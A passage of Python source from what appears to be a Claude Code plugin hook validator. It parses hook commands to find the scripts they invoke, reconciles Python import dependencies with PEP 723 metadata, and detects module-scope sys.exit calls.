    if s.endswith("&") and not s.endswith("&&"):
        s = s[:-1].rstrip()

    simple_commands = _split_compound_command(s)
    out: list[list[str]] = []
    for sc in simple_commands:
        try:
            tokens = shlex.split(sc, posix=True)
        except ValueError:
            # Unterminated quote or other shlex error — fall back to a single
            # whole-string token so downstream code can still make a best-effort
            # path guess, but record the malformed command so the caller can
            # raise a MAJOR (unbalanced quotes obscure what the hook will
            # actually run at event time).
            if malformed_out is not None:
                malformed_out.append(sc)
            tokens = [sc]
        if tokens:
            out.append(tokens)
    return out


def _resolve_plugin_vars(token: str, plugin_root: Path | None) -> str:
    """Substitute only CLAUDE_PLUGIN_ROOT references (both ${...} and $...).

    Other env vars (CLAUDE_PROJECT_DIR, CLAUDE_PLUGIN_DATA, $HOME, ...) are
    intentionally NOT substituted — they are resolved at runtime by Claude
    Code / the shell, and their values are not knowable statically.
    """
    if plugin_root:
        token = token.replace("${CLAUDE_PLUGIN_ROOT}", str(plugin_root))
        # A function, not a string: a Windows root holds backslashes, which re.sub
        # would read as escapes in a replacement string.
        token = _PLUGIN_ROOT_UNBRACED_RE.sub(lambda _m: str(plugin_root), token)
    return token


def _relative_token_matches_plugin_file(script_path: Path, plugin_root: Path) -> bool:
    """True iff a bare relative script token names an existing file under plugin_root.

    Used to UPGRADE the relative-path advisory (TRDD-NS1XJNPH item 1): when the
    token provably matches a file in the plugin, the "does not resolve at
    runtime" diagnosis is certain and the message can name the exact fix.
    Pure existence probe — never reads content. (The unresolvable MAJOR
    suppression itself does not depend on this: a relative token that matches
    nothing is still suppressed, because it is unresolvable either way.)
    """
    if plugin_root is None:
        return False
    rel = str(script_path)
    if os.path.isabs(rel) or ".." in Path(rel).parts:
        return False
    try:
        return (plugin_root / rel).is_file()
    except OSError:
        return False


def _is_lintable_script(path_str: str) -> bool:
    """True if path's suffix is in the lintable-extensions set."""
    suffix = Path(path_str).suffix.lower()
    return suffix in LINTABLE_EXTENSIONS or suffix in {".rb", ".pl", ".php"}


# Interpreter name → invocation_mode tag. First token (basename) is looked up
# here; a version suffix like python3.12 is accepted via regex fallback.
# `py` is the Windows Python Launcher (ships with Python 3 on Windows); its
# version selectors like `-3.12` are handled by the generic boolean-flag
# skipper in _find_script_in_interpreter_args.
# `tsx` and `ts-node` are TypeScript runners that accept a .ts script path
# directly (like a Python interpreter). Treating them under the "node" mode
# is correct for runtime-dep-reconciliation purposes (they don't go through
# the uv/PEP 723 path).
_INTERPRETER_TAGS: dict[str, str] = {
    "python": "interpreter-python",
    "python3": "interpreter-python",
    "py": "interpreter-python",  # Windows Python Launcher
    "node": "node",
    "deno": "node",
    "bun": "node",
    "tsx": "node",
    "ts-node": "node",
    "bash": "bash",
    "sh": "bash",
    "zsh": "bash",
    "dash": "bash",
    "ruby": "ruby",
    "perl": "perl",
    "php": "php",
}
_PYTHON_VERSIONED_RE = re.compile(r"^python3\.\d+$")


def _classify_interpreter(first_token_name: str) -> str | None:
    """Given the basename of a simple command's first token, return the
    invocation_mode tag if it is a known interpreter — else None.

    Strips a trailing `.exe` (case-insensitive) to handle Windows binaries
    and normalizes to lowercase so case-insensitive filesystems (APFS,
    NTFS, FAT) produce stable results.
    """
    if not first_token_name:
        return None
    # Windows binaries carry a .exe suffix; strip (case-insensitively) first.
    lower = first_token_name.lower()
    if lower.endswith(".exe"):
        lower = lower[:-4]
    tag = _INTERPRETER_TAGS.get(lower)
    if tag:
        return tag
    if _PYTHON_VERSIONED_RE.match(lower):
        return "interpreter-python"
    return None


def _detect_venv_python(resolved_token: str) -> bool:
    """True if token looks like a path to a venv's Python binary.

    Matches both POSIX (`.venv/bin/python...`) and Windows (`.venv\\Scripts\\python.exe`)
    layouts. The directory name must literally be ".venv" or "venv" since other
    patterns (e.g. "/usr/bin/python3") must NOT be misclassified.
    Accepts any python binary name in that directory — `python`, `python3`,
    `python3.12`, with or without the Windows `.exe` suffix.
    """
    return bool(
        re.search(
            r"(?:^|[/\\])(?:\.venv|venv)[/\\](?:bin|Scripts)[/\\]python(?:3(?:\.\d+)?)?(?:\.exe)?\b",
            resolved_token,
            flags=re.IGNORECASE,
        )
    )


def _find_script_in_interpreter_args(tokens: list[str]) -> int | None:
    """Given an interpreter-led simple command, return the index of the first
    positional that looks like a script path, or None if there is none.

    Skips common option-with-value flags that do NOT precede a script:
      -m MODULE  / -c CODE   → script-less modes; return None entirely
      -X OPT   / -W OPT      → consumes one value then continues
      --                     → ends option parsing; next token is the script
      other single-dash flags (-u, -B, -E, ...) → boolean-ish, consume one token

    Note on `-W`: Python's `-W` flag takes a warning-action argument (e.g.
    `python -W ignore script.py`). Without special-casing it here, the
    argument `ignore` would be misclassified as the script path and the
    real script would be skipped. Same applies to `-X` (implementation
    options like `-X dev`).
    """
    i = 1
    n = len(tokens)
    while i < n:
        tok = tokens[i]
        if tok in ("-m", "-c"):
            # -m MODULE / -c CODE — no script path follows. Report as "no script".
            return None
        if tok in ("-X", "-W"):
            # -X OPT / -W ACTION — consume the next token as the option value
            # and continue. If the flag is the last token, just advance.
            i += 2
            continue
        if tok == "--":
            i += 1
            if i < n:
                return i
            return None
        if tok.startswith("-"):
            # Generic single-dash flag without a paired value (e.g. -u, -B).
            i += 1
            continue
        return i
    return None


def _find_script_in_uv_run(tokens: list[str]) -> tuple[int, str, tuple[str, ...]] | None:
    """Parse `uv run [flags] path.py [script-args]`.

    Returns (script_index, invocation_mode, explicit_deps) or None.

    invocation_mode is:
      - "uv-run-script"  if any `--script` flag was supplied
      - "uv-run-with"    if any `--with pkg[,pkg]` was supplied (and not --script)
      - "interpreter-python" otherwise (uv run transparently executes via project python)

    explicit_deps is the tuple of packages passed via --with flags (comma-split).
    """
    if len(tokens) < 3 or tokens[1] != "run":
        return None

    has_script = False
    with_deps: list[str] = []
    # Flags that consume their value as a separate token.
    # Verified against https://docs.astral.sh/uv/reference/cli/#uv-run
    # Do NOT include purely-boolean flags here — they consume 0 args.
    TWO_ARG_FLAGS = {
        "--python",
        "--with",
        "--with-editable",
        "--with-requirements",
        "--directory",
        "--project",
        "--extra",
        "--index",
        "--default-index",
        "--upgrade-package",
        "--reinstall-package",
        "--resolution",
        "--package",
        "--link-mode",
        "--exclude-newer",
        "--env-file",
    }

    i = 2
    n = len(tokens)
    while i < n:
        tok = tokens[i]
        # POSIX end-of-options marker. Everything after `--` is passed to the
        # subprocess verbatim — not parsed as uv flags. The next token (if
        # lintable) is the command/script; flag-looking tokens after `--` are
        # script args, NOT uv options.
        if tok == "--":
            i += 1
            break
        # `--script` and `--gui-script` both mark PEP-723-metadata-driven runs.
        if tok in ("--script", "--gui-script"):
            has_script = True
            i += 1
            continue
        # `--module MODULE` — like `python -m`, no script path follows; the
        # next positional is a module name, not a file. Signal "no script".
        if tok == "--module":
            return None
        # --flag=value form
        if tok.startswith("--") and "=" in tok:
            name, _, value = tok.partition("=")
            if name == "--with":
                with_deps.extend(p.strip() for p in value.split(",") if p.strip())
            i += 1
            continue
        if tok in TWO_ARG_FLAGS:
            # value is the next token
            if tok == "--with" and i + 1 < n:
                with_deps.extend(p.strip() for p in tokens[i + 1].split(",") if p.strip())
            i += 2
            continue
        if tok.startswith("-"):
            # Generic boolean flag (e.g. --quiet, --no-sync, --isolated,
            # --compile-bytecode, --all-extras, --no-editable, -q).
            i += 1
            continue
        # First positional — the script
        break

    if i >= n:
        return None
    script_token = tokens[i]
    if not _is_lintable_script(script_token):
        # Could be `uv run my-tool` (a script entry point), not a file path.
        return None

    if has_script:
        mode = "uv-run-script"
    elif with_deps:
        mode = "uv-run-with"
    else:
        mode = "interpreter-python"
    return (i, mode, tuple(with_deps))


def extract_script_paths(
    command: str,
    plugin_root: Path | None,
    malformed_out: list[str] | None = None,
    args: list[str] | None = None,
) -> list[ScriptRef]:
    """Extract every script reference from a hook command, with invocation_mode.

    Handles compound commands (`;`, `&&`, `||`, `|`), interpreter invocations
    (`python3 foo.py`, `node foo.js`, `bash foo.sh`), `uv run [--script]`,
    `${CLAUDE_PLUGIN_DATA}/.venv/bin/python foo.py`, `env python3 foo.py`,
    and direct script invocations (`./foo.py`). Skips pure side-effect simple
    commands like `unset VAR` and `cd /dir`.

    When ``malformed_out`` is a list, any simple command that ``shlex`` refuses
    to tokenize is appended to it. The canonical caller
    (``validate_command_hook``) surfaces these as MAJOR findings —
    unbalanced-quote commands produce ambiguous parses that can hide scripts
    from lint coverage.

    ``args`` is the v2.1.139 exec-form argv vector: in exec form the hook is
    ``{"command": "node", "args": ["${CLAUDE_PLUGIN_ROOT}/scripts/x.js", "--fix"]}``
    — i.e. the SCRIPT to lint lives in ``args[0]``, NOT inside ``command``.
    A pure ``command``-string scan therefore never sees it and the exec-form
    hook would evade script-lint coverage. When ``args`` is supplied, we fold
    it into the effective command (``command`` + the exec-form argv) BEFORE
    tokenizing, so the same interpreter/direct-invocation extraction recognizes
    the args-referenced script. ``shlex.join`` quotes each token because the
    exec-form argv is literal (no shell parsing), so an arg containing spaces
    survives intact instead of being mis-split. ``args=None`` (the default)
    leaves the legacy shell-form parsing byte-identical — this only ADDS
    coverage, it never changes how a plain ``command`` string is handled.

    The new canonical API — prefer this over extract_script_path which is
    retained for backwards compatibility.
    """
    # TRDD-K7UDCVTD: rewrite the operator spellings to the plain braced form BEFORE
    # tokenizing, because the default word may hold spaces, quotes or a `;` that
    # would split it. Left as they were, the token kept its `$` and the script was
    # dropped without a finding. Exec-form ``args`` see no shell, so no operator
    # expands there and they are left alone.
    command = _PLUGIN_ROOT_OPERATOR_RE.sub("${CLAUDE_PLUGIN_ROOT}", command)
    effective_command = command
    if args:
        # Exec form: append the literal argv so the script in args[0] is scanned.
        joined_args = shlex.join(str(a) for a in args)
        effective_command = f"{command} {joined_args}".strip() if command else joined_args
    refs: list[ScriptRef] = []
    for original_tokens in _tokenize_hook_command(effective_command, malformed_out=malformed_out):
        if not original_tokens:
            continue
        # Strip leading env-var-assignment tokens: `FOO=bar python3 foo.py`
        # → the command proper is `python3 foo.py`; the assignment only sets
        # env vars for the child process and is semantically invisible to the
        # "what's being invoked" question.
        tokens = list(original_tokens)
        while tokens and _ENV_ASSIGNMENT_RE.match(tokens[0]):
            tokens.pop(0)
        if not tokens:
            continue
        first = _resolve_plugin_vars(tokens[0], plugin_root)
        first_name = Path(first).name

        # 1. Skip pure-side-effect simple commands (unset / cd / export / source ...)
        if first_name in SHELL_NOOPS:
            continue

        # 2. uv / uvx — uvx is a package executor, not a local-script runner
        if first_name == "uv":
            r = _find_script_in_uv_run(tokens)
            if r is not None:
                idx, mode, deps = r
                script_token = _resolve_plugin_vars(tokens[idx], plugin_root)
                if "$" not in script_token:
                    refs.append(
                        ScriptRef(
                            path=Path(script_token),
                            invocation_mode=mode,
                            simple_command=tuple(tokens),
                            explicit_deps=deps,
                        )
                    )
            continue
        if first_name in ("uvx", "pipx"):
            # These invoke remote packages; no local script to lint. The
            # package-executor WARN in validate_command_hook covers the risk.
            continue

        # 3. Venv Python binary — the hook explicitly targets a venv's python
        if _detect_venv_python(first):
            venv_idx: int | None = _find_script_in_interpreter_args(tokens)
            if venv_idx is not None:
                script_token = _resolve_plugin_vars(tokens[venv_idx], plugin_root)
                if _is_lintable_script(script_token) and "$" not in script_token:
                    refs.append(
                        ScriptRef(
                            path=Path(script_token),
                            invocation_mode="venv-python",
                            simple_command=tuple(tokens),
                        )
                    )
            continue

        # 4. Standard interpreter (python3, node, bash, ruby, perl, php, ...)
        interp_mode: str | None = _classify_interpreter(first_name)
        if interp_mode is not None:
            interp_idx: int | None = _find_script_in_interpreter_args(tokens)
            if interp_idx is not None and interp_idx < len(tokens):
                script_token = _resolve_plugin_vars(tokens[interp_idx], plugin_root)
                if _is_lintable_script(script_token) and "$" not in script_token:
                    refs.append(
                        ScriptRef(
                            path=Path(script_token),
                            invocation_mode=interp_mode,
                            simple_command=tuple(tokens),
                        )
                    )
            continue

        # 5. `env [-S] [-i] [...] [VAR=value ...] python3 foo.py`
        # The env utility accepts VAR=value assignments before the command
        # (this is its primary use case — setting env vars for a subprocess).
        # e.g. `env FOO=bar PYTHONPATH=./lib python3 foo.py`. Skip those so
        # we land on the actual interpreter token.
        if first_name == "env":
            j = 1
            while j < len(tokens):
                t = tokens[j]
                if t == "-S":
                    j += 1
                    continue
                if t == "--":
                    j += 1
                    break
                if t.startswith("-"):
                    j += 1
                    continue
                if _ENV_ASSIGNMENT_RE.match(t):
                    # VAR=value before the command — consume and continue.
                    j += 1
                    continue
                break
            if j < len(tokens):
                sub = tokens[j:]
                sub_name = Path(_resolve_plugin_vars(sub[0], plugin_root)).name
                sub_mode = _classify_interpreter(sub_name)
                if sub_mode is not None:
                    env_idx: int | None = _find_script_in_interpreter_args(sub)
                    if env_idx is not None and env_idx < len(sub):
                        script_token = _resolve_plugin_vars(sub[env_idx], plugin_root)
                        if _is_lintable_script(script_token) and "$" not in script_token:
                            refs.append(
                                ScriptRef(
                                    path=Path(script_token),
                                    invocation_mode=sub_mode,
                                    simple_command=tuple(tokens),
                                )
                            )
            continue

        # 6. Direct script invocation — first token IS the script
        first_resolved = first
        if "$" not in first_resolved and _is_lintable_script(first_resolved):
            refs.append(
                ScriptRef(
                    path=Path(first_resolved),
                    invocation_mode="direct",
                    simple_command=tuple(tokens),
                )
            )

    return refs


def extract_script_path(command: str, plugin_root: Path | None) -> Path | None:
    """Legacy single-path extractor.

    Retained for backwards compatibility with existing callers and tests.
    Returns the FIRST script path found by extract_script_paths, or None.
    New code should call extract_script_paths directly and act on the
    invocation_mode of each ScriptRef.
    """
    refs = extract_script_paths(command, plugin_root)
    return refs[0].path if refs else None


# ---------------------------------------------------------------------------
# Python script analysis helpers — used by the runtime-dep reconciliation
# check to decide whether a hook's invocation style will actually be able to
# resolve the referenced script's imports.
# ---------------------------------------------------------------------------


def _is_sys_path_mutation(func: ast.expr) -> bool:
    """True iff ``func`` is ``sys.path.insert`` / ``sys.path.append``."""
    if not isinstance(func, ast.Attribute) or func.attr not in ("insert", "append"):
        return False
    inner = func.value
    return (
        isinstance(inner, ast.Attribute)
        and inner.attr == "path"
        and isinstance(inner.value, ast.Name)
        and inner.value.id == "sys"
    )


def _sys_path_insert_sibling_modules(tree: ast.AST, anchors: list[Path]) -> set[str]:
    """Module stems made importable by a ``sys.path.insert(0, <dir>)`` of a
    LOCAL subdir — so ``import X`` after it is a local sibling, not a missing
    PyPI dep.

    Two resolution passes, both gated by the SAME on-disk existence check
    (the FN-safety invariant — only dirs that ACTUALLY EXIST in the plugin
    contribute module names, so a genuinely-missing PyPI dep with no such
    local dir is never silenced):

      1. Issue #62 — the literal path segments live INSIDE the insert call::

             sys.path.insert(0, str(Path(plugin_root) / "scripts" / "oauth_rotator"))
             import supervisor   # → scripts/oauth_rotator/supervisor.py, NOT PyPI

         The string-literal segments are extracted from the insert argument
         (the variable base, e.g. ``plugin_root``, is the anchor) and joined
         onto each candidate anchor dir (full chain, plus any single segment
         as a direct subdir of an anchor).

      2. Issue #75 — the insert argument is a VARIABLE bound to a path built
         elsewhere (an assignment / list-append / loop)::

             candidates.append(Path(plugin_root) / "scripts" / "lib")
             for d in candidates:
                 if (d / "user_mem_lib.py").is_file():
                     sys.path.insert(0, str(d))
                     import user_mem_lib   # → scripts/lib/user_mem_lib.py, NOT PyPI

         This pass fires ONLY when at least one insert has a non-literal
         (variable) argument, and harvests the full ordered literal segment
         chains from every ``Path()/seg/...`` division chain and every
         ``*.join(...)`` call in the module, resolving each full chain (no
         single-segment fallback → kept precise) against the anchors.
    """
    out: set[str] = set()

    def _add_dir_modules(d: Path) -> None:
        if not d.is_dir():
            return
        for f in d.iterdir():
            if f.is_file() and f.suffix == ".py":
                out.add(f.stem)
            elif f.is_dir() and (f / "__init__.py").exists():
                out.add(f.name)

    def _ordered_literal_segments(node: ast.AST) -> list[str]:
        # ast.walk yields the `/`-chain operands in REVERSE source order, so sort
        # the literal path segments by their (line, col) position to recover the
        # on-disk order (e.g. ``…/scripts/lib``). `os.path.join(...)` args are
        # already in source order but sorting by position is harmless for them too.
        seg_pos: list[tuple[tuple[int, int], str]] = []
        for sub in ast.walk(node):
            if isinstance(sub, ast.Constant) and isinstance(sub.value, str):
                pos = (getattr(sub, "lineno", 0), getattr(sub, "col_offset", 0))
                for part in sub.value.replace("\\", "/").split("/"):
                    if part and part not in (".", ".."):
                        seg_pos.append((pos, part))
        seg_pos.sort()
        return [s for _, s in seg_pos]

    insert_calls = [
        n
        for n in ast.walk(tree)
        if isinstance(n, ast.Call) and n.args and _is_sys_path_mutation(n.func)
    ]
    if not insert_calls:
        return out

    # (1) Issue #62 — string-literal segments INSIDE the insert argument itself
    #     (e.g. `sys.path.insert(0, str(Path(root) / "scripts" / "oauth_rotator"))`).
    #     Full chain onto the anchor PLUS any single segment as a subdir of the
    #     anchor (the original #62 behavior — preserved verbatim).
    any_variable_insert = False
    for call in insert_calls:
        segs = _ordered_literal_segments(call.args[-1])
        if not segs:
            any_variable_insert = True  # arg is a variable / has no literal segments
            continue
        for anchor in anchors:
            cand = anchor
            for s in segs:
                cand = cand / s
            _add_dir_modules(cand)  # full segment chain (source order) onto the anchor
            for s in segs:
                _add_dir_modules(anchor / s)  # any single segment as a subdir of the anchor

    # (2) Issue #75 — the insert argument is a VARIABLE bound to a path built
    #     elsewhere (`candidates.append(Path(root) / "scripts" / "lib"); for d in
    #     candidates: sys.path.insert(0, str(d))`). The literal segments live in a
    #     `Path()/seg/...` chain or an `os.path.join(...)` call, NOT in the insert
    #     call. Harvest those FULL ordered chains module-wide and resolve each full
    #     chain against the anchors. No single-segment fallback here → stray bare
    #     segments (e.g. a lone "scripts") are not over-resolved. FN-safe: only
    #     dirs that EXIST on disk contribute names, so a genuinely-missing PyPI dep
    #     (no such local dir) is never silenced.
    if any_variable_insert:
        chains: list[list[str]] = []
        for node in ast.walk(tree):
            if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Div):
                segs = _ordered_literal_segments(node)
                if segs:
                    chains.append(segs)
            elif (
                isinstance(node, ast.Call)
                and isinstance(node.func, ast.Attribute)
                and node.func.attr == "join"
            ):
                # os.path.join / posixpath.join — args are individual segments.
                seg_pos: list[tuple[tuple[int, int], str]] = []
                for arg in node.args:
                    if isinstance(arg, ast.Constant) and isinstance(arg.value, str):
                        pos = (getattr(arg, "lineno", 0), getattr(arg, "col_offset", 0))
                        for part in arg.value.replace("\\", "/").split("/"):
                            if part and part not in (".", ".."):
                                seg_pos.append((pos, part))
                seg_pos.sort()
                segs = [s for _, s in seg_pos]
                if segs:
                    chains.append(segs)
        for segs in chains:
            for anchor in anchors:
                cand = anchor
                for s in segs:
                    cand = cand / s
                _add_dir_modules(cand)
    return out


def detect_python_third_party_imports(script_path: Path, plugin_script_dir: Path | None = None) -> set[str]:
    """Parse a Python file with ast and return the set of third-party module
    root names it imports.

    - Stdlib modules (per sys.stdlib_module_names) are excluded.
    - Intra-plugin imports (sibling modules in scripts/ named the same) are
      excluded so plugins using multi-file layouts do not trip the check.
    - Relative imports (from . import x) are never third-party.
    - Dynamic imports (importlib.import_module, __import__) are out of scope —
      static-only detection by design.

    On SyntaxError or missing file, returns an empty set; the caller is
    expected to surface those errors through separate channels.
    """
    if not script_path.exists() or not script_path.is_file():
        return set()
    try:
        source = script_path.read_text(encoding="utf-8")
    except (OSError, UnicodeDecodeError):
        return set()
    try:
        tree = ast.parse(source, filename=str(script_path))
    except SyntaxError:
        return set()

    local_siblings: set[str] = set()
    if plugin_script_dir and plugin_script_dir.is_dir():
        for sibling in plugin_script_dir.iterdir():
            if sibling.is_file() and sibling.suffix == ".py":
                local_siblings.add(sibling.stem)
            elif sibling.is_dir() and (sibling / "__init__.py").exists():
                local_siblings.add(sibling.name)

    # Issue #62 — modules made importable by a literal `sys.path.insert(...)` of
    # a local subdir (e.g. `import supervisor` after inserting scripts/oauth_rotator)
    # are local siblings, NOT missing PyPI deps. Resolve against the script's own
    # dir, the plugin script root, and the plugin root.
    anchors: list[Path] = [script_path.parent]
    if plugin_script_dir:
        anchors.append(plugin_script_dir)
        anchors.append(plugin_script_dir.parent)
    local_siblings |= _sys_path_insert_sibling_modules(tree, anchors)

    third_party: set[str] = set()
    # Walk Import / ImportFrom at any depth so try/except-guarded imports
    # (e.g. `try: import pycozo except ImportError: ...`) are still detected —
    # the PSS bug fits this exact pattern.
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                root = alias.name.split(".", 1)[0]
                if root and root not in PYTHON_STDLIB_MODULES and root not in local_siblings:
                    third_party.add(root)
        elif isinstance(node, ast.ImportFrom):
            if node.level and node.level > 0:
                continue  # relative import
            if node.module is None:
                continue
            root = node.module.split(".", 1)[0]
            if root and root not in PYTHON_STDLIB_MODULES and root not in local_siblings:
                third_party.add(root)
    return third_party


_PEP723_BLOCK_RE = re.compile(
    r"(?m)^# /// script\s*$\n(?P<body>(?:^#(?: .*)?\n)+)^# ///\s*$",
)


def detect_pep723_deps(script_path: Path) -> list[str] | None:
    """Parse a PEP 723 inline script metadata block and return its
    dependencies list.

    Returns:
      - list[str] if the block exists and parses (empty list is possible).
      - None if there is no PEP 723 block at all.

    A malformed block (unbalanced markers, invalid TOML, non-list deps field)
    returns an empty list — the caller can treat that as "block present but
    unusable" which still fails reconciliation. We do not surface parse
    errors here; that belongs in a dedicated linter pass if ever needed.
    """
    if not script_path.exists() or not script_path.is_file():
        return None
    try:
        source = script_path.read_text(encoding="utf-8")
    except (OSError, UnicodeDecodeError):
        return None
    match = _PEP723_BLOCK_RE.search(source)
    if not match:
        return None
    body_lines = match.group("body").splitlines()
    toml_source_lines: list[str] = []
    for line in body_lines:
        # Each line starts with "#"; strip one optional space after it.
        if line.startswith("# "):
            toml_source_lines.append(line[2:])
        elif line.startswith("#"):
            toml_source_lines.append(line[1:])
        else:
            toml_source_lines.append(line)
    toml_text = "\n".join(toml_source_lines)

    try:
        import tomllib  # Python 3.11+
    except ImportError:  # pragma: no cover — CPV requires Python 3.11+
        return []

    try:
        data = tomllib.loads(toml_text)
    except tomllib.TOMLDecodeError:
        return []
    deps = data.get("dependencies")
    if not isinstance(deps, list):
        return []
    return [str(d) for d in deps]


# Well-known import-name ≠ PyPI-name mappings. When a PEP 723 `dependencies`
# block declares e.g. "pillow", the script's `import PIL` statement should be
# considered covered. Without this map, the reconciler would flag every such
# case as a missing declaration. This is a CONSERVATIVE list — only mappings
# that are standard and unambiguous are included. When in doubt, rely on the
# per-module case: import name == PyPI name (after case / dash normalization).
#
# Each entry maps ONE PyPI distribution name to the set of import-time module
# roots it provides. PyPI names use the canonical form (lowercase, dashes).
_PYPI_TO_IMPORT_NAMES: dict[str, frozenset[str]] = {
    "pillow": frozenset({"pil"}),
    "beautifulsoup4": frozenset({"bs4"}),
    "opencv_python": frozenset({"cv2"}),
    "opencv_python_headless": frozenset({"cv2"}),
    "opencv_contrib_python": frozenset({"cv2"}),
    "pyyaml": frozenset({"yaml"}),
    "scikit_learn": frozenset({"sklearn"}),
    "scikit_image": frozenset({"skimage"}),
    "attrs": frozenset({"attr", "attrs"}),
    "msgpack_python": frozenset({"msgpack"}),
    "python_dateutil": frozenset({"dateutil"}),
    "python_levenshtein": frozenset({"levenshtein", "_levenshtein"}),
    "python_dotenv": frozenset({"dotenv"}),
    "python_multipart": frozenset({"multipart"}),
    "python_ldap": frozenset({"ldap"}),
    "mysqlclient": frozenset({"mysqldb", "_mysql"}),
    "psycopg2": frozenset({"psycopg2"}),
    "psycopg2_binary": frozenset({"psycopg2"}),
    "pyjwt": frozenset({"jwt"}),
    "pycryptodome": frozenset({"crypto"}),
    "pycryptodomex": frozenset({"cryptodome"}),
    "protobuf": frozenset({"google"}),  # google.protobuf
    "google_api_python_client": frozenset({"googleapiclient"}),
    "google_cloud_storage": frozenset({"google"}),
    "docopt_ng": frozenset({"docopt"}),
    "click_spinner": frozenset({"click_spinner"}),
    "pynacl": frozenset({"nacl"}),
    "qrcode": frozenset({"qrcode"}),
    "pyserial": frozenset({"serial"}),
    "pygments": frozenset({"pygments"}),
    "pymongo": frozenset({"pymongo", "bson", "gridfs"}),
    "paho_mq": frozenset({"paho"}),
    "paho_mqtt": frozenset({"paho"}),
    "grpcio": frozenset({"grpc"}),
    "grpcio_tools": frozenset({"grpc_tools"}),
    "azure_storage_blob": frozenset({"azure"}),
    "azure_identity": frozenset({"azure"}),
    "boto3": frozenset({"boto3", "botocore"}),
}


def _strip_dep_name(dep_spec: str) -> str:
    """Extract the normalized project name from a PEP 508 requirement spec.

    Examples:
      "pycozo[embedded]>=0.7.6" → "pycozo"
      "httpx ; python_version>='3.10'" → "httpx"
      "my-pkg" → "my_pkg" (normalized to importable name form)
      "Scikit-Learn==1.5" → "scikit_learn"
    """
    # Strip environment markers (after ;), extras (brackets), version specifiers.
    spec = dep_spec.split(";", 1)[0].strip()
    spec = re.split(r"[\[<>=!~ ]", spec, maxsplit=1)[0].strip()
    # PEP 503 name normalization: lowercase, runs of [-_.] collapse to single _
    return re.sub(r"[-_.]+", "_", spec).lower()


def _import_names_covered_by(dep_spec: str) -> set[str]:
    """Return all import-name roots considered "covered" by a single PEP 508 dep.

    For most packages this is just {normalized_name}. For known-alias packages
    (see _PYPI_TO_IMPORT_NAMES) the set is extended with the alias imports.
    All names are normalized (lowercase, underscores).
    """
    canonical = _strip_dep_name(dep_spec)
    covered = {canonical}
    aliases = _PYPI_TO_IMPORT_NAMES.get(canonical)
    if aliases:
        covered.update(aliases)
    return covered


def _is_sys_exit_call(node: ast.AST) -> bool:
    """Recognize `sys.exit(...)`, `os._exit(...)`, `exit(...)`, or `quit(...)`.

    All four terminate the hook process at import time, short-circuiting the
    event handler that Claude Code expects to run. `os._exit` skips cleanup
    handlers — the PSS-class "fatal dep missing" pattern could equally well
    use it.
    """
    if not isinstance(node, ast.Expr) or not isinstance(node.value, ast.Call):
        return False
    func = node.value.func
    if isinstance(func, ast.Name) and func.id in ("exit", "quit"):
        return True
    if isinstance(func, ast.Attribute):
        target = func.value
        if func.attr == "exit" and isinstance(target, ast.Name) and target.id == "sys":
            return True
        if func.attr == "_exit" and isinstance(target, ast.Name) and target.id == "os":
            return True
    return False


def _is_raise_system_exit(node: ast.AST) -> bool:
    """Recognize `raise SystemExit(...)` or bare `raise SystemExit`."""
    if not isinstance(node, ast.Raise) or node.exc is None:
        return False
    exc = node.exc
    if isinstance(exc, ast.Call) and isinstance(exc.func, ast.Name) and exc.func.id == "SystemExit":
        return True
    if isinstance(exc, ast.Name) and exc.id == "SystemExit":
        return True
    return False


def _is_dunder_main_guard(node: ast.AST) -> bool:
    """True for the canonical ``if __name__ == "__main__":`` entrypoint guard.

    ONLY the exact equality form (either operand order) — NOT ``!=``, NOT a
    membership test, NOT any other condition. Code under this guard runs ONLY
    when the file is executed as a script, never on import, so a ``sys.exit``
    there is the correct entrypoint idiom (``sys.exit(main())``), not an
    import-time process kill (issue #58). The walker must NOT descend into it.
    """
    if not isinstance(node, ast.If):
        return False
    test = node.test
    if not isinstance(test, ast.Compare) or len(test.ops) != 1 or len(test.comparators) != 1:
        return False
    if not isinstance(test.ops[0], ast.Eq):
        return False

    def _is_name_dunder(n: ast.AST) -> bool:
        return isinstance(n, ast.Name) and n.id == "__name__"

    def _is_str_main(n: ast.AST) -> bool:
        return isinstance(n, ast.Constant) and n.value == "__main__"

    left, right = test.left, test.comparators[0]
    return (_is_name_dunder(left) and _is_str_main(right)) or (_is_str_main(left) and _is_name_dunder(right))


def _walk_module_scope(node: ast.AST, hits: list[int]) -> None:
    """Walk a module-scope AST subtree, collecting `sys.exit`/`SystemExit`
    line numbers. Descends into import-time-reachable constructs (If, Try,
    For, While, With — all execute on module load) but STOPS at function,
    async function, and class definition bodies (those only run when called).

    This catches the PSS v3.1.0 pattern where the fatal `sys.exit` lived
    inside a top-level `try/except ImportError:` block, plus:
      - if-blocks (documented by the original implementation)
      - try/except/else/finally (new — the PSS pattern)
      - for/while loops evaluated at import time (rare but legal)
      - with-blocks at module scope
    """
    if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
        return  # Stop: these bodies don't run at import time.
    if _is_dunder_main_guard(node):
        return  # Body runs ONLY as a script, never on import — safe entrypoint (#58).
    # Statement nodes (Expr, Raise, If, Try, For, While, With, ...) always have
    # a `lineno` attribute — ast.AST itself does not, hence the explicit check.
    if _is_sys_exit_call(node) and isinstance(node, ast.stmt):
        hits.append(node.lineno)
        return
    if _is_raise_system_exit(node) and isinstance(node, ast.stmt):
        hits.append(node.lineno)
        return
    # Descend into import-time-reachable container nodes.
    for child in ast.iter_child_nodes(node):
        _walk_module_scope(child, hits)


def detect_module_scope_sys_exit(script_path: Path) -> list[int]:
    """Return line numbers where the script calls sys.exit(), exit(), or
    raises SystemExit at MODULE scope.

    Module-scope SystemExit is especially dangerous in hook scripts because
    ANY importer (including the hook process itself, via module load) is
    killed. This was the proximate mechanism of the PSS v3.1.0 hook crash.

    The detector recurses through every import-time-reachable AST construct
    (module body, if/else, try/except/else/finally, for, while, with) but
    stops at function/class bodies — those only execute when explicitly
    invoked, not on import.

    Returns a list of 1-based line numbers. Empty if none found or the file
    cannot be parsed.
    """
    if not script_path.exists() or not script_path.is_file():
        return []
    try:
        source = script_path.read_text(encoding="utf-8")
    except (OSError, UnicodeDecodeError):
        return []
    try:
        tree = ast.parse(source, filename=str(script_path))
    except SyntaxError:
        return []

    hits: list[int] = []
    for node in tree.body:
        _walk_module_scope(node, hits)
    return sorted(set(hits))


# ---------------------------------------------------------------------------
# Runtime-dep reconciliation
# ---------------------------------------------------------------------------


def reconcile_python_runtime_deps(
    ref: ScriptRef,
    plugin_root: Path | None,
    hooks_json_data: dict[str, Any] | None,
